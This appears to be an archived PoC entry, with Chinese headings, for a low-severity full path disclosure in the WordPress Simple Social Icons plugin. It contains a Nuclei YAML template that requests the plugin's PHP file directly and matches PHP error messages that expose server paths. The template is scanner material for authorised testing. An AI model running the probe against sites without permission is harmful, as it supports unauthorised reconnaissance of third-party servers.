---
title: 'wordpress-simple-social-icons-fpd: WordPress Simple Social Icons - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Simple Social Icons
published: '2026-01-27'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-simple-social-icons-fpd.yaml
biupoc_url: https://poc.biu.life/ti/x43Oq7hH5xepXnXGk3qpbBAGo97qhTKK30JvfuKz8wlOIaR4B_c03XvIQCcqy7sCuTJjle9K6iylbQWgnAbG3MFONz747P9Epqio_qPyYHqC_EQbRKh6ydxRW1JAU7knQ67l
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-simple-social-icons-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
---

# wordpress-simple-social-icons-fpd: WordPress Simple Social Icons - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/x43Oq7hH5xepXnXGk3qpbBAGo97qhTKK30JvfuKz8wlOIaR4B_c03XvIQCcqy7sCuTJjle9K6iylbQWgnAbG3MFONz747P9Epqio_qPyYHqC_EQbRKh6ydxRW1JAU7knQ67l) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Simple Social Icons
- **收录日期**：2026-01-27
- **PoC 状态**：Public

## 描述

WordPress Plugin Simple Social Icons files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wordpress-simple-social-icons-fpd

info:
  name: WordPress Simple Social Icons - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin Simple Social Icons files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/simple-social-icons/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/plugins/simple-social-icons"
  tags: wp,wordpress,wp-plugin,fpd,simple-social-icons,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/simple-social-icons/simple-social-icons.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "simple-social-icons")'
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:","failed to open stream")'
        condition: and
# digest: 4a0a00473045022100ab75b791ea5113cda0a7f0901cc9f75e4f73a894ea9374014bc20d4bed86cb830220346721f16ecef25654cac61fd0dec5df37395cd669952ff6c25330eda26af68a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wordpress-simple-social-icons-fpd-wordpress-simple-social-icons-full-path-disclosure.yaml`](../../pocs/2026/2026_wordpress-simple-social-icons-fpd-wordpress-simple-social-icons-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-simple-social-icons-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
